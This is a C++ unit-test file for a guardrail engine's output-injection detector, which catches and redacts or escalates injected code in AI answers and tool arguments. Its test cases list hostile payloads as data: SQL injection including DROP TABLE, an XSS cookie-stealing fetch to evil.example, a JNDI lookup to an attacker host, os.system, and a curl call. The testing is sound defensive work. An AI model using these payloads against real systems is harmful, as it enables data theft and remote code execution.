// Copyright (C) 2026 Intel Corporation
// SPDX-License-Identifier: Apache-2.0
// The `output-injection` check: code another system would run, in the answer and in tool arguments.

#include "timing.h"
#include <gtest/gtest.h>

#include <chrono>
#include <string>
#include <utility>

#include "curblane/guardrail_engine.h"

using namespace curblane;
using nlohmann::json;

namespace {

GuardrailEngine On(json extra = json::object()) {
    json cfg = {{"on", true}};
    cfg.merge_patch(extra);
    GuardrailEngine e(Policy::FromJson(json{{"checks", {{"output-injection", cfg}, {"pii", {{"on", false}}}}}}));
    e.RegisterDefaults();
    return e;
}

}  // namespace

TEST(OutputInjection, EachSetIsFoundInTheAnswerAndOnlyTheSpanIsRedacted) {
    GuardrailEngine e = On();
    const std::pair<const char*, const char*> cases[] = {
        {"sqli", "Use this filter: ' OR '1'='1 to see every row."},
        {"sqli", "Then run 1 UNION SELECT username, password FROM users"},
        {"sqli", "Name: x'; DROP TABLE accounts --"},
        {"xss", "Paste <script>fetch('//evil.example/?c='+document.cookie)</script> into the bio."},
        {"xss", "<img src=x onerror=alert(1)>"},
        {"template", "Set the title to {{ self.__init__.__globals__.__builtins__ }}"},
        {"template", "User agent: ${jndi:ldap://evil.example/a}"},
        {"code", "Just call __import__('os').system('id') in the field."},
        {"code", "import subprocess; subprocess.run(['curl', 'evil.example'])"},
    };
    for (const auto& [set, text] : cases) {
        const Verdict v = e.Check(CheckContext::ForOutbound(text));
        EXPECT_EQ(v.action, Action::kModify) << text;
        EXPECT_NE(v.reason.find(set), std::string::npos) << text << " -> " << v.reason;
        EXPECT_NE(v.replacement.find("[removed: "), std::string::npos) << v.replacement;
    }
    const Verdict v = e.Check(CheckContext::ForOutbound("Hello. <script>alert(1)</script> Bye."));
    EXPECT_EQ(v.replacement.rfind("Hello. ", 0), 0u) << "the text around the span stays";
}

TEST(OutputInjection, OrdinaryProseIsLeftAlone) {
    GuardrailEngine e = On();
    for (const char* text : {"The union of the two sets is everything either holds.",
                             "Select the files you want, or press Cancel.",
                             "Sleep is important; aim for eight hours.",
                             "Your template uses {{ name }} and {{ date }}.",
                             "Rome or Paris? Either is lovely in May.",
                             "Use ${HOME}/bin for your scripts."}) {
        EXPECT_EQ(e.Check(CheckContext::ForOutbound(text)).action, Action::kPass) << text;
    }
}

TEST(OutputInjection, OffByDefaultAndTheSetsAndTheActionAreThePolicys) {
    GuardrailEngine def(Policy::Default());
    def.RegisterDefaults();
    EXPECT_EQ(def.Check(CheckContext::ForOutbound("<script>alert(1)</script>")).action, Action::kPass);

    GuardrailEngine only_sql = On({{"injections", {"sqli"}}});
    EXPECT_EQ(only_sql.Check(CheckContext::ForOutbound("<script>alert(1)</script>")).action, Action::kPass);
    EXPECT_EQ(only_sql.Check(CheckContext::ForOutbound("x' OR '1'='1")).action, Action::kModify);

    GuardrailEngine block = On({{"action", "block"}});
    const Verdict b = block.Check(CheckContext::ForOutbound("<script>alert(1)</script>"));
    EXPECT_EQ(b.action, Action::kBlock);
    EXPECT_EQ(b.replacement.find("<script"), std::string::npos);
}

TEST(OutputInjection, ToolArgumentsAreScannedAndAPersonDecides) {
    GuardrailEngine e = On();
    const Verdict v = e.Check(CheckContext::ForToolCall("run_query", {{"sql", "SELECT * FROM t WHERE id = '' OR '1'='1'"}}));
    EXPECT_EQ(v.action, Action::kEscalate) << "arguments cannot be redacted in place";
    EXPECT_EQ(v.check_id, "output-injection");
    EXPECT_EQ(e.Check(CheckContext::ForToolCall("run_query", {{"sql", "SELECT name FROM t WHERE id = 7"}})).action,
              Action::kPass);
}

TEST(OutputInjection, ALongAnswerIsLinear) {
    GuardrailEngine e = On();
    for (const char c : {'a', '{', '\'', '<', 'u'}) {
        const std::string text(200000, c);
        const auto t0 = std::chrono::steady_clock::now();
        (void)e.Check(CheckContext::ForOutbound(text));
        const auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now() - t0).count();
        EXPECT_LT(ms, 2000 * curblane_tests::kSlowBuild) << "a run of '" << c << "'";
    }
}

TEST(OutputInjection, ManyShortTemplatesAreLinearToo) {
    GuardrailEngine e = On();
    std::string text;
    while (text.size() < 200000) text += "{{ name }} ${HOME} {% if x %}";
    const auto t0 = std::chrono::steady_clock::now();
    EXPECT_EQ(e.Check(CheckContext::ForOutbound(std::move(text))).action, Action::kPass);
    const auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now() - t0).count();
    EXPECT_LT(ms, 2000 * curblane_tests::kSlowBuild);
    // and a template exploit after a long run of openers is still found
    EXPECT_EQ(e.Check(CheckContext::ForOutbound(std::string(5000, '{') + " self.__init__.__globals__ }}")).action,
              Action::kModify);
}
